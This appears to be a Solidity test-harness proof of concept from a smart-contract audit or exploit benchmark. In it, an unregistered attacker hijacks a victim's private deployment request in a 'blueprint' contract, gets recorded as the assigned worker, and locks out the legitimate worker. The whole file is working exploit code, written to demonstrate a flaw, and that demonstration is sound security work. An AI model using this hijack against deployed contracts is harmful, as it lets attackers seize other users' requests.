// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address worker = address(0xBEEF);
        address victim = address(0xCAFE);
        address attacker = address(0xBAD);

        _attacker(attacker);
        _victim(victim);

        // Legitimate worker registers a public key.
        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");

        // Victim creates a private deployment request naming the legitimate worker.
        vm.prank(victim);
        (bytes32 projectId, bytes32 requestID) = blueprint.createProjectIDAndPrivateDeploymentRequest(
            bytes32(uint256(1)), "proposal", worker, "url"
        );

        // Unregistered attacker attempts to hijack the private request.
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(
            abi.encodeCall(blueprint.submitDeploymentRequest, (projectId, requestID))
        );
        assertTrue(ok, "attacker hijack failed");

        // Verify the attacker is recorded as the assigned worker.
        (, address deployWorkerAddr) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorkerAddr, attacker, "attacker not assigned");

        // Legitimate worker can no longer pick up the request.
        vm.prank(worker);
        vm.expectRevert();
        blueprint.submitDeploymentRequest(projectId, requestID);
    }
}
